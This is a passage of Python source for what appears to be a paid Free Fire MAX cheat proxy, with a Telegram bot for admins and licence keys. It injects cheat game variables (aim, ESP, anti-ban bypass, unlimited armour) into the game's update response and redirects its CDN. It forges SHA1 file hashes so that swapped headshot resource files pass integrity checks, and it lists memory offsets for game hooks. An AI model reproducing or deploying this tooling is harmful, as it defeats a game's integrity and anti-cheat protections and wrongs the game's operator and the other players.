    "InGameItemMarkAlphaValue": {"var_type": "float", "var_value": "1.0"},
}

FULL_VISUAL_PRO_OVERRIDES = {
    "EnableLUTHighQuality": {"var_type": "bool", "var_value": "false"},
    "EnableLUTMidQuality": {"var_type": "bool", "var_value": "false"},
    "EnableBloom": {"var_type": "bool", "var_value": "false"},
    "EnablePlaneAO": {"var_type": "bool", "var_value": "false"},
    "EnableAOFields": {"var_type": "bool", "var_value": "false"},
    "EnableRimLighting": {"var_type": "bool", "var_value": "false"},
    "EnableBlackWhite": {"var_type": "bool", "var_value": "false"},
    "ShowBlackWhiteEffect": {"var_type": "bool", "var_value": "false"},
    "EnableCharacterBackLight": {"var_type": "bool", "var_value": "false"},
    "CharacterRecvShadow": {"var_type": "bool", "var_value": "false"},
    "DisableTerrainBlendingShadow": {"var_type": "bool", "var_value": "true"},
    "FlashEffectScale": {"var_type": "float", "var_value": "0.0"},
    "EnableGoldenAgeLensFlare": {"var_type": "bool", "var_value": "false"},
    "OpenBrightnessStretch": {"var_type": "bool", "var_value": "true"},
    "DefaultBrightnessStretchThreshold": {"var_type": "float", "var_value": "0.0"},
    "DefaultBrightnessStretchSpeed": {"var_type": "float", "var_value": "99.0"},
    "PVPFireShakeEnable": {"var_type": "bool", "var_value": "false"},
    "PVEFireShakeEnable": {"var_type": "bool", "var_value": "false"},
}

FAST_UI_PRO_OVERRIDES = {
    "UIScreenOptimization": {"var_type": "bool", "var_value": "true"},
    "UIScreenDelayFrame": {"var_type": "int", "var_value": "0"},
    "OptUIPanel": {"var_type": "bool", "var_value": "true"},
    "EnableHighFreqPanelIsolation": {"var_type": "bool", "var_value": "true"},
    "UpdateUISprite": {"var_type": "bool", "var_value": "true"},
    "OptNGUIGetCompnentsGc": {"var_type": "bool", "var_value": "true"},
    "LazyCreateUIWidgetConers": {"var_type": "bool", "var_value": "true"},
    "OptimzeFrameTimeOB37": {"var_type": "bool", "var_value": "true"},
    "AllowForceCheckBtnChange": {"var_type": "bool", "var_value": "true"},
    "PanelLateUpdateToPreCull": {"var_type": "bool", "var_value": "true"},
    "EnablePanelUpdateSelfInterval": {"var_type": "bool", "var_value": "true"},
    "PanelUpdateSelfInterval": {"var_type": "int", "var_value": "0"},
    "UIDrawCallUseShaderNameCache": {"var_type": "bool", "var_value": "true"},
    "ForceSkipUIPanel": {"var_type": "bool", "var_value": "false"},
    "ForceSkipBigMapEnable": {"var_type": "bool", "var_value": "false"},
}

GAMEPLAY_EXTRA_OVERRIDES = {
    "CanReloadContinueShoot": {"var_type": "bool", "var_value": "true"},
    "StopWeaponNetworkFireOnReloadSync": {"var_type": "bool", "var_value": "false"},
    "WeaponStateMachineStartFiringOnlyDoOnce": {"var_type": "bool", "var_value": "true"},
    "CanRunSpeedUpSkillContinueShoot": {"var_type": "bool", "var_value": "true"},
    "CanInvincibleContinueShoot": {"var_type": "bool", "var_value": "true"},
    "CanInvincibleReloadAndSwapWeapon": {"var_type": "bool", "var_value": "true"},
    "CanSwapWeaponContinueShoot": {"var_type": "bool", "var_value": "true"},
    "CanEnterWalkContinueShoot": {"var_type": "bool", "var_value": "true"},
    "MaxAP": {"var_type": "float", "var_value": "999.0"},
    "DamageResistPerAP": {"var_type": "float", "var_value": "5.0"},
    "DefaultBagCapacity": {"var_type": "int", "var_value": "9999"},
    "PickupInstantTime": {"var_type": "float", "var_value": "0.0"},
    "SwapWeaponCD": {"var_type": "float", "var_value": "0.0"},
    "SwitchWeaponInterval": {"var_type": "float", "var_value": "0.0"},
    "GroupInviteCoolDown": {"var_type": "float", "var_value": "0.0"},
    "MaxJumpHeight": {"var_type": "float", "var_value": "20.0"},
    "HighFallingHeight": {"var_type": "float", "var_value": "999.0"},
    "FountainHighFallingHeight": {"var_type": "float", "var_value": "999.0"},
    "LowGravityAreaFallingHeight": {"var_type": "float", "var_value": "999.0"},
    "StropFallingDamageMax": {"var_type": "int", "var_value": "0"},
    "EnableFireOnStrop": {"var_type": "bool", "var_value": "true"},
    "EnableStropDash": {"var_type": "bool", "var_value": "true"},
    "EnableStropAimAssist": {"var_type": "bool", "var_value": "true"},
}

GAME_OFFSETS = {
    "version": "2026-12-20",
    "source": "dump.cs + script.json (Free Fire MAX)",
    "methods": {
        "COW.GameConfig::get_ResetGuest":                            {"rva": "0x6d62a50", "va": "0x6dfb257a50"},
        "COW.GameConfig::get_ResetGuestBeforeLogin":                 {"rva": "0x6d62b04", "va": "0x6dfb257b04"},
        "COW.GameFacade::ClientUsingVersion":                        {"rva": "0x7817474", "va": "0x6dfbd0c474"},
        "COW.GameFacade::CurrentLocalPlayer":                        {"rva": "0x77fbec4", "va": "0x6dfbcf0ec4"},
        "COW.GameFacade::CurrentLocalPlayerWithPending":             {"rva": "0x77fd240", "va": "0x6dfbcf2240"},
        "COW.GameFacade::CurrentLocalPlayerID":                      {"rva": "0x77fd408", "va": "0x6dfbcf2408"},
        "COW.GameFacade::CurrentLocalPlayerTeamIndex":               {"rva": "0x77fdb48", "va": "0x6dfbcf2b48"},
        "COW.GameFacade::IsLocalTeammate":                           {"rva": "0x77fc6a4", "va": "0x6dfbcf16a4"},
        "COW.GameFacade::IsLocalTeammateIncludeDead":                {"rva": "0x77fc9e4", "va": "0x6dfbcf19e4"},
        "COW.GameFacade::IsLocalPlayerOrObServerFPPMode":            {"rva": "0x77fcc40", "va": "0x6dfbcf1c40"},
        "COW.GameFacade::IsLocalPlayerOrObserverTarget":             {"rva": "0x77feb98", "va": "0x6dfbcf3b98"},
        "COW.GameFacade::IsLocalPlayerOrObserverTargetTeammate":     {"rva": "0x77fecb4", "va": "0x6dfbcf3cb4"},
        "COW.GameFacade::get_IsLocalPlayerHideByCameraMode":         {"rva": "0x77f4f38", "va": "0x6dfbcf9f38"},
        "COW.GameFacade::set_IsLocalPlayerHideByCameraMode":         {"rva": "0x77f4fc0", "va": "0x6dfbce9fc0"},
        "COW.GrenadeLine::OnShowGrenadeLineChanged":                 {"rva": "0x7e0c554", "va": "0x6dfc301554"},
        "COW.GrenadeLine::get_ShowGrenadeLine":                      {"rva": "0x7e0c490", "va": "0x6dfc301490"},
        "COW.GrenadeLine::set_ShowGrenadeLine":                      {"rva": "0x7e0c4d8", "va": "0x6dfc3014d8"},
        "COW.GrenadeLine::PrepareGrenadeLine":                       {"rva": "0x7e0d5e4", "va": "0x6dfc3025e4"},
        "COW.GrenadeLine::SetLinePositionOp":                        {"rva": "0x7e11884", "va": "0x6dfc306884"},
        "COW.GrenadeLine::SetLinePositions":                         {"rva": "0x7e133dc", "va": "0x6dfc3083dc"},
        "COW.GamePlay.Player::UpdateBehavior":                       {"rva": "0x733f584", "va": "0x6dfb834584"},
        "COW.GamePlay.Player::UpdateBehaviorOutOfControl":           {"rva": "0x733f704", "va": "0x6dfb834704"},
        "COW.GamePlay.Player::OnWeaponReloadSpeedChanged":           {"rva": "0x7369fc4", "va": "0x6dfb85efc4"},
        "COW.GamePlay.Player::get_InSwapWeaponCD":                   {"rva": "0x72f4db8", "va": "0x6dfb7e9db8"},
        "COW.GamePlay.Player::IsFoldWingGliding":                    {"rva": "0x73f8e90", "va": "0x6dfb8ede90"},
        "COW.GamePlay.Player::GetHeadTF":                            {"rva": "0x731711c", "va": "0x6dfb80c11c"},
        "COW.GamePlay.Player::GetHeadColliderForHitReport":          {"rva": "0x739e800", "va": "0x6dfb893800"},
        "COW.GamePlay.Player::get_HeadCollider":                     {"rva": "0x72f32d4", "va": "0x6dfb7e82d4"},
        "COW.GamePlay.Player::get_RootTransform":                    {"rva": "0x72edd14", "va": "0x6dfb7e2d14"},
        "COW.GamePlay.Player::get_BoneRootTransform":                {"rva": "0x72f7f4c", "va": "0x6dfb7ecf4c"},
        "COW.GamePlay.Player::get_CurHP":                            {"rva": "0x732b280", "va": "0x6dfb820280"},
        "COW.GamePlay.Player::set_CurHP":                            {"rva": "0x735f58c", "va": "0x6dfb85458c"},
        "COW.GamePlay.Player::IsReallyInStealth":                    {"rva": "0x72e4ef4", "va": "0x6dfb7d9ef4"},
        "COW.GamePlay.Player::IsReallyInStealthByUID":               {"rva": "0x73aedd0", "va": "0x6dfb8a3dd0"},
        "COW.GamePlay.Player::get_IsMovableEntity":                  {"rva": "0x73ba0c0", "va": "0x6dfb8af0c0"},
        "COW.GamePlay.Player::get_NickName":                         {"rva": "0x72ef8cc", "va": "0x6dfb7e48cc"},
        "COW.GamePlay.Player::get_FixedNickNameWithAlias":           {"rva": "0x72ef980", "va": "0x6dfb7e4980"},
        "COW.GamePlay.Player::GetPlayerNickName":                    {"rva": "0x73d3d4c", "va": "0x6dfb8c8d4c"},
        "COW.GamePlay.PlayerNetwork::UpdateBehavior":                {"rva": "0x76fcb0c", "va": "0x6dfbbf1b0c"},
        "COW.GamePlay.PlayerNetwork::OnWeaponReloadSpeedChanged":    {"rva": "0x7702acc", "va": "0x6dfbbf7acc"},
        "COW.GamePlay.PlayerNetwork::SocialLobbyUpdateNickName":     {"rva": "0x770cc08", "va": "0x6dfbc01c08"},
        "COW.GamePlay.PlayerReaper::get_HeadCollider":               {"rva": "0x80d79ac", "va": "0x6dfc5cc9ac"},
        "COW.GamePlay.PlayerRushingPets::UpdateBehavior":            {"rva": "0x80dc8fc", "va": "0x6dfc5d18fc"},
        "COW.GamePlay.PlayerWereWolves::UpdateBehavior":             {"rva": "0x80e8574", "va": "0x6dfc5dd574"},
        "COW.GamePlay.Player_Watching::UpdateBehavior":              {"rva": "0x80f669c", "va": "0x6dfc5eb69c"},
        "COW.GamePlay.Player_Watching::GetHeadTF":                   {"rva": "0x80f6ad0", "va": "0x6dfc5ebad0"},
        "COW.GamePlay.AttackableBaseLevelObject::get_LockedAimingCollider": {"rva": "0x75449c4", "va": "0x6dfba399c4"},
        "COW.GamePlay.AttackableBaseLevelObject::set_LockedAimingCollider": {"rva": "0x7544a50", "va": "0x6dfba39a50"},
        "COW.GamePlay.AttackableBaseLevelObject::get_IsMovableEntity":      {"rva": "0x7544f40", "va": "0x6dfba39f40"},
        "COW.GamePlay.AttackableEntity::get_LockedAimingCollider":          {"rva": "0x7545358", "va": "0x6dfba3a358"},
        "COW.GamePlay.AttackableEntity::set_LockedAimingCollider":          {"rva": "0x75453dc", "va": "0x6dfba3a3dc"},
        "COW.GamePlay.AttackableEntity::get_IsMovableEntity":               {"rva": "0x7545a90", "va": "0x6dfba3aa90"},
        "COW.WeaponPropertyUtil::GetWeaponReloadSpeed":              {"rva": "0x5bee3dc", "va": "0x6dfa0e33dc"},
    },
    "fields": {
        "COW.GrenadeLine::m_ShowGrenadeLine":                  {"offset": "0x30"},
        "COW.GrenadeLine::m_GrenadeLine":                      {"offset": "0x38"},
        "UMA.UMAData::isLocalPlayer":                          {"offset": "0x80"},
        "UMA.UMAData::m_IsLocalPlayerUma":                     {"offset": "0xe8"},
        "COW.GameVarDef::GrenadeLinePotentialHintEnabled":     {"offset": "0x3635"},
        "COW.GameVarDef::GrenadeLineSplitPotenialHintEnabled": {"offset": "0x3636"},
        "COW.ResourceIDDef::INGAME_GRENADELINE":               {"offset": "0x5e00"},
        "COW.ResourceIDDef::INGAME_GRENADELINE_GREEN":         {"offset": "0x5e04"},
        "COW.ResourceIDDef::INGAME_GRENADELINE_BABOON":        {"offset": "0x5e08"},
        "COW.GamePlay.Player::OriginalNickName":               {"offset": "0x518"},
        "COW.GamePlay.LevelObjectAttackableEntity::m_IsMovableEntity": {"offset": "0x88"},
    },
    "enums": {
        "LockedAimingCollider": 2,
        "EBuffBehavior_WeaponReloadSpeedScale": 101,
        "EBuffBehavior_WeaponReloadSpeedByAmmo": 153,
        "EBuffBehavior_PEDAddWeaponScatterRate": 188,
    },
    "classes": {
        "COW.GameSettingData": {"rva": "0x3378cac", "va": "0x6df786dcac"},
        "COW.GameConfig":      {"rva": "0x6b46198", "va": "0x6dfb03b198"},
    },
    "not_found": [
        "COW.GrenadeLine::Update",
        "C_NetGate::M_NetGate_NeedSend",
        "C_MsgConv::M_MsgConv_Convert",
        "C_Weapon::M_Weapon_ScatterRate",
        "C_Weapon::M_Weapon_ReloadSpeed",
        "Player::SetNickname",
    ],
}

BANNED_IPS = {}
IP_BLACKLIST = set()
SCHEDULED_TASKS = []
DAILY_BONUS = {}
USER_REPUTATION = {}
USER_ACHIEVEMENTS = {}
QUIZ_ANSWERS = {}
GUESS_NUMBERS = {}
ADMIN_ACTIVITY = {}
ADMIN_GROUPS = {}
NOTIFICATIONS = []
FAVORITES = {}

# ==================== KEEP ALIVE ====================
def keep_alive():
    while True:
        try:
            requests.get(f"http://localhost:{PORT}/api/ping", timeout=5)
            print(f"[{datetime.now()}] Keep-alive ping sent")
        except:
            pass
        time.sleep(240)


@app.route('/api/ping')
def ping():
    return jsonify({'status': 'alive', 'time': datetime.now().isoformat()})


threading.Thread(target=keep_alive, daemon=True).start()


# ==================== HELPERS ====================
def load_admins_data():
    default = {"admins": [], "logs": []}
    try:
        if os.path.exists(ADMINS_FILE):
            with open(ADMINS_FILE, 'r', encoding='utf-8') as f:
                data = json.load(f)
            if isinstance(data, list):
                data = {"admins": [{"id": str(x), "name": "", "role": "admin",
                                    "permissions": {"manage_keys": True, "broadcast": False,
                                                    "change_ui": False, "manage_admins": False,
                                                    "server_control": False}} for x in data], "logs": []}
            data.setdefault('admins', [])
            data.setdefault('logs', [])
            # Миграция: добавляем permissions тем, у кого их нет
            for a in data['admins']:
                if 'permissions' not in a or not isinstance(a.get('permissions'), dict):
                    a['permissions'] = {
                        "manage_keys": True,
                        "broadcast": a.get('role') in ('owner', 'superadmin'),
                        "change_ui": a.get('role') in ('owner', 'superadmin'),
                        "manage_admins": a.get('role') in ('owner', 'superadmin'),
                        "love_menu": a.get('role') == 'owner',
                        "love_links": a.get('role') == 'owner',
                        "love_text": a.get('role') == 'owner',
                        "love_effects": a.get('role') == 'owner',
                        "love_panel": a.get('role') == 'owner',
                        "love_bots": a.get('role') == 'owner',
                        "love_uninstall": a.get('role') == 'owner',
                        "server_control": a.get('role') in ('owner', 'superadmin'),
                    }
            return data
    except Exception as e:
        print(f"[TG] load admins error: {e}")
    return default


def save_admins_data(data):
    try:
        with open(ADMINS_FILE, 'w', encoding='utf-8') as f:
            json.dump(data, f, ensure_ascii=False, indent=2)
        return True
    except Exception as e:
        print(f"[TG] save admins error: {e}")
        return False


def tg_log(action, by_id, target=""):
    try:
        data = load_admins_data()
        logs = data.get('logs', [])
        logs.append({
            'at': datetime.now().isoformat(),
            'by': str(by_id),
            'action': action,
            'target': str(target)
        })
        data['logs'] = logs[-200:]
        save_admins_data(data)
    except Exception as e:
        print(f"[TG] log error: {e}")


def get_user_role(chat_id):
    cid = str(chat_id).strip()
    owner_id = str(globals().get("TELEGRAM_OWNER_ID", "")).strip()
    admin_id = str(globals().get("TELEGRAM_ADMIN_ID", "")).strip()

    if cid and (cid == owner_id or (owner_id == "" and cid == admin_id)):
        return "owner"

    # если совпал старый ADMIN_ID — тоже считаем владельцем только если он не задан отдельно
    if owner_id == "" and admin_id and cid == admin_id:
        return "owner"

    try:
        uid = int(cid)
        if uid in globals().get("TELEGRAM_SUPER_ADMIN_IDS", set()):
            return "superadmin"
    except Exception:
        pass

    # проверка по ADMINS_FILE / списку админов
    try:
        afile = globals().get("ADMINS_FILE")
        if afile and os.path.exists(afile):
            with open(afile, "r", encoding="utf-8") as f:
                data = json.load(f)
            lst = data.get("admins", []) if isinstance(data, dict) else data
            for a in lst:
                if isinstance(a, dict) and str(a.get("id")).strip() == cid:
                    r = a.get("role", "admin")
                    if cid == owner_id:
                        return "owner"
                    return r
    except Exception:
        pass

    if cid == admin_id:
        return "owner"

    return "guest"



def has_permission(chat_id, permission):
    role = get_user_role(chat_id)
    if role == "owner":
        return True
    data = load_admins_data()
    for a in data.get('admins', []):
        if str(a.get('id')) == str(chat_id):
            return a.get('permissions', {}).get(permission, False)
    return False


def is_tg_admin(chat_id):
    return get_user_role(chat_id) in ("owner", "superadmin", "admin")


def is_super_or_owner(chat_id):
    return get_user_role(chat_id) in ("owner", "superadmin")


def is_main_admin(chat_id):
    return get_user_role(chat_id) == "owner"


def set_admin_pass_hash(new_hash):
    try:
        with open(PASS_FILE, 'w', encoding='utf-8') as f:
            f.write(new_hash)
        return True
    except Exception:
        return False


def role_emoji(role):
    return {"owner": "👑", "superadmin": "⭐", "admin": "🎖", "guest": "🚫"}.get(role, "🎖")


def normalize_key(value):
    return re.sub(r"\s+", "", str(value or "")).upper()


def generate_key(prefix="TIGRAN-MDZ-PROXY"):
    prefix = normalize_key(prefix) or "TIGRAN-MDZ-PROXY"
    alphabet = string.ascii_uppercase + string.digits
    random_part = ''.join(secrets.choice(alphabet) for _ in range(10))
    return f"{prefix}-{random_part}"


def save_data():
    data = {
        'user_configs': user_configs,
        'registered_ips': registered_ips,
        'generated_keys': generated_keys,
        'key_expiry': {ip: exp.isoformat() for ip, exp in key_expiry.items()},
        'user_profiles': user_profiles,
        'favorites': FAVORITES
    }
    try:
        with open(DATA_FILE, 'w') as f:
            json.dump(data, f, indent=2)
    except Exception as e:
        print(f"Error saving data: {e}")


def load_data():
    global user_configs, registered_ips, generated_keys, key_expiry, user_profiles, FAVORITES
    if os.path.exists(DATA_FILE):
        try:
            with open(DATA_FILE, 'r') as f:
                data = json.load(f)
            user_configs = data.get('user_configs', {})
            registered_ips = data.get('registered_ips', {})
            generated_keys = data.get('generated_keys', {})
            user_profiles = data.get('user_profiles', {})
            FAVORITES = data.get('favorites', {})
            key_expiry = {}
            for ip, exp_str in data.get('key_expiry', {}).items():
                try:
                    key_expiry[ip] = datetime.fromisoformat(exp_str)
                except:
                    pass
            print(f"Loaded data: {len(generated_keys)} keys, {len(registered_ips)} IPs")
        except Exception as e:
            print(f"Error loading data: {e}")
            user_configs = {}
            registered_ips = {}
            generated_keys = {}
            key_expiry = {}
            user_profiles = {}
            FAVORITES = {}
    else:
        print("No existing data file found. Starting fresh.")
        user_configs = {}
        registered_ips = {}
        generated_keys = {}
        key_expiry = {}
        user_profiles = {}
        FAVORITES = {}
        save_data()


load_data()
load_lang()
load_translations_cache()


def get_server_status():
    if not os.path.exists(STATUS_FILE):
        return {"active": True, "message": "Server is Active", "update_url": "https://t.me/Papajidarkayuofc7"}
    try:
        with open(STATUS_FILE, 'r', encoding='utf-8') as f:
            return json.load(f)
    except:
        return {"active": True, "message": "Server is Active", "update_url": "https://t.me/Papajidarkayuofc7"}


def set_server_status(active, message="", update_url="https://t.me/Papajidarkayuofc7"):
    data = {"active": active, "message": message, "update_url": update_url}
    with open(STATUS_FILE, 'w', encoding='utf-8') as f:
        json.dump(data, f)


def get_client_ip():
    if TRUST_PROXY and request.headers.get('X-Forwarded-For'):
        return request.headers.get('X-Forwarded-For').split(',')[0].strip()
    if TRUST_PROXY and request.headers.get('X-Real-IP'):
        return request.headers.get('X-Real-IP').strip()
    return request.remote_addr or "0.0.0.0"


def check_rate_limit(store, ip, max_requests, window_seconds):
    now = _time.time()
    store[ip] = [t_ for t_ in store[ip] if now - t_ < window_seconds]
    if len(store[ip]) >= max_requests:
        return False
    store[ip].append(now)
    return True


def is_login_locked(ip):
    now = _time.time()
    _login_attempts[ip] = [t_ for t_ in _login_attempts[ip] if now - t_ < LOGIN_LOCKOUT_SECONDS]
    return len(_login_attempts[ip]) >= MAX_LOGIN_ATTEMPTS


def record_failed_login(ip):
    _login_attempts[ip].append(_time.time())


def clear_login_attempts(ip):
    _login_attempts.pop(ip, None)


def safe_join_cdn(path):
    if not path:
        return ""
    cleaned = path.replace("\\", "/").lstrip("/")
    parts = [p for p in cleaned.split("/") if p and p != ".." and p != "."]
    if any(".." in p for p in parts):
        return None
    return "/".join(parts)


def get_user_config(client_ip):
    if client_ip not in user_configs:
        user_configs[client_ip] = DEFAULT_CONFIG.copy()
        save_data()
    else:
        changed = False
        for k, v in DEFAULT_CONFIG.items():
            if k not in user_configs[client_ip]:
                user_configs[client_ip][k] = v
                changed = True
        if changed:
            save_data()
    return user_configs[client_ip]


def get_overrides_for_ip(client_ip):
    config = get_user_config(client_ip)
    overrides = {}
    if config.get("BYPASSV1", False): overrides.update(ANTI_BAN_OVERRIDES)
    if config.get("BACKJUMPV1", False): overrides.update(BACKJUMPV1_OVERRIDES)
    if config.get("HIGH_SENSI", False): overrides.update(HIGH_SENSI_OVERRIDES)
    if config.get("ZIG_ZAG_MOVE", False): overrides.update(ZIG_ZAG_MOVE_OVERRIDES)
    if config.get("SPEED_RUN", False): overrides.update(SPEED_RUN_OVERRIDES)
    if config.get("HIGH_JUMP", False): overrides.update(HIGH_JUMP_OVERRIDES)
    if config.get("HP_AP_MAX", False): overrides.update(HP_AP_MAX_OVERRIDES)
    if config.get("LOOT_MASTER", False): overrides.update(LOOT_MASTER_OVERRIDES)
    if config.get("AIM_PRO", False): overrides.update(AIM_PRO_OVERRIDES)
    if config.get("HEADSHOT_PRO", False): overrides.update(HEADSHOT_PRO_OVERRIDES)
    if config.get("ESP_RADAR", False): overrides.update(ESP_RADAR_OVERRIDES)
    if config.get("BYPASS_PRO", False): overrides.update(BYPASS_PRO_OVERRIDES)
    if config.get("FULL_BRIGHT_PRO", False): overrides.update(FULL_BRIGHT_PRO_OVERRIDES)
    if config.get("MEGA_RADAR", False): overrides.update(MEGA_RADAR_OVERRIDES)
    if config.get("HINT_MASTER", False): overrides.update(HINT_MASTER_OVERRIDES)
    if config.get("LOUD_ENEMY", False): overrides.update(LOUD_ENEMY_OVERRIDES)
    if config.get("QUIET_SELF", False): overrides.update(QUIET_SELF_OVERRIDES)
    if config.get("INSTANT_USE", False): overrides.update(INSTANT_USE_OVERRIDES)
    if config.get("LOOT_MEGA", False): overrides.update(LOOT_MEGA_OVERRIDES)
    if config.get("WIDE_FOV", False): overrides.update(WIDE_FOV_OVERRIDES)
    if config.get("NO_CAMERA_SHAKE", False): overrides.update(NO_CAMERA_SHAKE_OVERRIDES)
    if config.get("HUD_NAMES_PRO", False): overrides.update(HUD_NAMES_PRO_OVERRIDES)
    if config.get("SPRINT_COMBO", False): overrides.update(SPRINT_COMBO_OVERRIDES)
    if config.get("SWIM_PRO", False): overrides.update(SWIM_PRO_OVERRIDES)
    if config.get("FLY_GLIDE_PRO", False): overrides.update(FLY_GLIDE_PRO_OVERRIDES)
    if config.get("FAST_SWITCH_PRO", False): overrides.update(FAST_SWITCH_PRO_OVERRIDES)
    if config.get("ANIM_SPEED_PRO", False): overrides.update(ANIM_SPEED_PRO_OVERRIDES)
    if config.get("NO_RECOIL_PRO", False): overrides.update(NO_RECOIL_PRO_OVERRIDES)
    if config.get("VEHICLE_PRO_V3", False): overrides.update(VEHICLE_PRO_V3_OVERRIDES)
    if config.get("BALLISTIC_PRO", False): overrides.update(BALLISTIC_PRO_OVERRIDES)
    if config.get("EMOTE_MASTER", False): overrides.update(EMOTE_MASTER_OVERRIDES)
    if config.get("SILENT_SELF", False): overrides.update(SILENT_SELF_OVERRIDES)
    if config.get("AWARE_ENEMY", False): overrides.update(AWARE_ENEMY_OVERRIDES)
    if config.get("UAV_SUPER", False): overrides.update(UAV_SUPER_OVERRIDES)
    if config.get("SPECTATOR_PRO", False): overrides.update(SPECTATOR_PRO_OVERRIDES)
    if config.get("JUMPPAD_GOD", False): overrides.update(JUMPPAD_GOD_OVERRIDES)
    if config.get("GLIDER_PRO", False): overrides.update(GLIDER_PRO_OVERRIDES)
    if config.get("PHOTO_MODE_PRO", False): overrides.update(PHOTO_MODE_PRO_OVERRIDES)
    if config.get("AUTO_AIM_PRO", False): overrides.update(AUTO_AIM_PRO_OVERRIDES)
    if config.get("VEHICLE_GOD", False): overrides.update(VEHICLE_GOD_OVERRIDES)
    if config.get("HIT_SHOW_PRO", False): overrides.update(HIT_SHOW_PRO_OVERRIDES)
    if config.get("MULTI_PING_PRO", False): overrides.update(MULTI_PING_PRO_OVERRIDES)
    if config.get("MOVEMENT_MASTER_PRO", False): overrides.update(MOVEMENT_MASTER_PRO_OVERRIDES)
    if config.get("REPLAY_PRO", False): overrides.update(REPLAY_PRO_OVERRIDES)
    if config.get("VIEW_DISTANCE_PRO", False): overrides.update(VIEW_DISTANCE_PRO_OVERRIDES)
    if config.get("UI_AUDIO_PRO", False): overrides.update(UI_AUDIO_PRO_OVERRIDES)
    if config.get("HITMARKER_PRO", False): overrides.update(HITMARKER_PRO_OVERRIDES)
    if config.get("MAP_MARKER_PRO", False): overrides.update(MAP_MARKER_PRO_OVERRIDES)
    if config.get("FULL_VISUAL_PRO", False): overrides.update(FULL_VISUAL_PRO_OVERRIDES)
    if config.get("FAST_UI_PRO", False): overrides.update(FAST_UI_PRO_OVERRIDES)
    if config.get("GAMEPLAY_EXTRA", False): overrides.update(GAMEPLAY_EXTRA_OVERRIDES)
    return overrides


def sha1_b64(data):
    return base64.b64encode(hashlib.sha1(data).digest()).decode()


def patch_fileinfo(original_text, config):
    if not config.get("HS_NECK", False) and not config.get("HS_CHEST", False):
        return original_text
    lines = original_text.splitlines()
    new_lines = []
    cache_res_file = os.path.join(BASE_DIR, "cache_res")
    cache_res2_file = os.path.join(BASE_DIR, "cache_res2")
    for line in lines:
        if line.startswith("cache_res,"):
            if config.get("HS_NECK", False) and os.path.exists(cache_res_file):
                try:
                    with open(cache_res_file, "rb") as f:
                        gz_data = f.read()
                    raw_data = gzip.decompress(gz_data)
                    new_line = f"cache_res,{sha1_b64(raw_data)},{len(raw_data)},0,{sha1_b64(gz_data)},{len(gz_data)},True,0"
                    new_lines.append(new_line)
                except:
                    new_lines.append(line)
            elif config.get("HS_CHEST", False) and os.path.exists(cache_res2_file):
                try:
                    with open(cache_res2_file, "rb") as f:
                        gz_data = f.read()
                    raw_data = gzip.decompress(gz_data)
                    new_line = f"cache_res,{sha1_b64(raw_data)},{len(raw_data)},0,{sha1_b64(gz_data)},{len(gz_data)},True,0"
                    new_lines.append(new_line)
                except:
                    new_lines.append(line)
            else:
                new_lines.append(line)
        else:
            new_lines.append(line)
    return "\n".join(new_lines)


def modify_ver_response(response_text, client_ip):
    try:
        data = json.loads(response_text)
        cdn_url = f"https://{request.host}/cdn/live/ABHotUpdates/"
        data["cdn_url"] = cdn_url
        data["backup_cdn_url"] = cdn_url
        data["abhotupdate_cdn_url"] = cdn_url
        overrides = get_overrides_for_ip(client_ip)
        if overrides:
            gamevar = data.get("gamevar", "")
            for var_name, override in overrides.items():
                gamevar += f"\n{var_name},{var_name},{override['var_type']},{override['var_value']},,"
            data["gamevar"] = gamevar
        return json.dumps(data)
    except:
        return response_text


# ==================== USER PROFILES ====================
def get_user_profile(client_ip):
    if client_ip not in user_profiles:
        user_profiles[client_ip] = {
            "first_seen": datetime.now().isoformat(),
            "last_seen": datetime.now().isoformat(),
            "logins": 0,
            "nickname": "",
            "favorite_features": [],
            "presets": {}
        }
        save_data()
    return user_profiles[client_ip]


def update_user_profile(client_ip):
    profile = get_user_profile(client_ip)
    profile["last_seen"] = datetime.now().isoformat()
    profile["logins"] = profile.get("logins", 0) + 1
    save_data()


def save_preset(client_ip, name, config_data):
    profile = get_user_profile(client_ip)
    if "presets" not in profile:
        profile["presets"] = {}
    profile["presets"][name] = config_data
    save_data()


def apply_preset(client_ip, name):
    profile = get_user_profile(client_ip)
    preset = profile.get("presets", {}).get(name)
    if not preset:
        return False
    config = get_user_config(client_ip)
    for k, v in preset.items():
        if k in config:
            config[k] = v
    save_data()
    return True


# ==================== TELEGRAM API ====================
def tg_api(method, params=None):
    if not TELEGRAM_BOT_TOKEN:
        return None
    url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/{method}"
    try:
        if params:
            data = urllib.parse.urlencode(params).encode()
            req = urllib.request.Request(url, data=data)
        else:
            req = urllib.request.Request(url)
        with urllib.request.urlopen(req, timeout=30) as resp:
            return json.loads(resp.read().decode())
    except Exception as e:
        print(f"[TG] Error {method}: {e}")
        return None


def tg_send(chat_id, text):
    return tg_api("sendMessage", {"chat_id": chat_id, "text": text, "parse_mode": "HTML"})


def tg_send_buttons(chat_id, text, buttons):
    if not TELEGRAM_BOT_TOKEN:
        return None
    return tg_api("sendMessage", {
        "chat_id": chat_id, "text": text, "parse_mode": "HTML",
        "reply_markup": json.dumps({"inline_keyboard": buttons})
    })


def tg_answer_callback(callback_id, text="", alert=False):
    return tg_api("answerCallbackQuery", {
        "callback_query_id": callback_id, "text": text,
        "show_alert": "true" if alert else "false"
    })


def tg_edit_message(chat_id, message_id, text, buttons=None):
    params = {"chat_id": chat_id, "message_id": message_id, "text": text, "parse_mode": "HTML"}
    if buttons:
        params["reply_markup"] = json.dumps({"inline_keyboard": buttons})
    return tg_api("editMessageText", params)


def tg_notify_admin(text):
    if TELEGRAM_ADMIN_ID and TELEGRAM_BOT_TOKEN:
        tg_send(TELEGRAM_ADMIN_ID, text)


def tg_notify_all_admins(text):
    try:
        tg_send(TELEGRAM_ADMIN_ID, text)
    except:
        pass
    data = load_admins_data()
    for a in data.get('admins', []):
        try:
            tg_send(a['id'], text)
        except:
            pass


def tg_get_file(file_id):
    res = tg_api("getFile", {"file_id": file_id})
    if res and res.get("ok"):
        return res["result"].get("file_path")
    return None


def tg_download_file(file_path, save_to):
    try:
        url = f"https://api.telegram.org/file/bot{TELEGRAM_BOT_TOKEN}/{file_path}"
        r = requests.get(url, timeout=60)
        if r.status_code == 200:
            with open(save_to, "wb") as f:
                f.write(r.content)
            return True
    except:
        pass
    return False


# ==================== UI: КНОПКИ ====================
PAGE_SIZE = 5


def tg_main_menu(chat_id):
    role = get_user_role(chat_id)
    if role == "guest":
        tg_send(chat_id, t("access.denied"))
        return

    is_super = role in ("owner", "superadmin")
    is_owner = role == "owner"

    buttons = [
        [
            {"text": t("btn.keys"), "callback_data": "menu_keys_0"},
